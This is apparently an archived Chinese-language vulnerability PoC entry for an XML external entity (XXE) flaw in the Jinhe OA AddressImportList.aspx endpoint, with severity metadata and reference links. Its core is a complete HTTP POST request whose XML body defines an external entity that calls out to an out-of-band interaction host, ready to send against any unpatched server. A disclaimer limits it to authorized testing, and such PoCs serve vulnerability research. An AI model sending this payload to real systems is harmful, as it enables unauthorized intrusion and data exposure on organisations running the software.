---
title: 金和OA AddressImportList.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-10-21'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1980536254122561536
biupoc_url: https://poc.biu.life/ti/JM10Mwk6q3A3engmbGfzVREBa8uxzOPzUwa_np4uCD_485bzh2iKGAikzA-Xf6x4UVkcTUVssnZJ_a4_AfS_JSA6
references:
- https://mrxn.net/jswz/jhsoft-AddressImportList-xxe.html
- https://ddpoc.com/DVB-2025-10284.html
- https://cn-sec.com/archives/4609252.html
- https://cn-sec.com/archives/tag/addressimportlist
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4654845.html
---

# 金和OA AddressImportList.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JM10Mwk6q3A3engmbGfzVREBa8uxzOPzUwa_np4uCD_485bzh2iKGAikzA-Xf6x4UVkcTUVssnZJ_a4_AfS_JSA6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-10-21
- **PoC 状态**：Public

## 描述

金和OA AddressImportList.aspx XXE漏洞

## PoC

```http
POST /c6/Jhsoft.Web.addressbook/AddressImportList.aspx/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 166
Content-Type: application/xml
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://d3vgo6fmei5a4h23cngghqqgira6guauj.oast.site/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-addressimportlist-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-addressimportlist-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1980536254122561536
- https://mrxn.net/jswz/jhsoft-AddressImportList-xxe.html
- https://ddpoc.com/DVB-2025-10284.html
- https://cn-sec.com/archives/4609252.html
- https://cn-sec.com/archives/tag/addressimportlist
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4654845.html
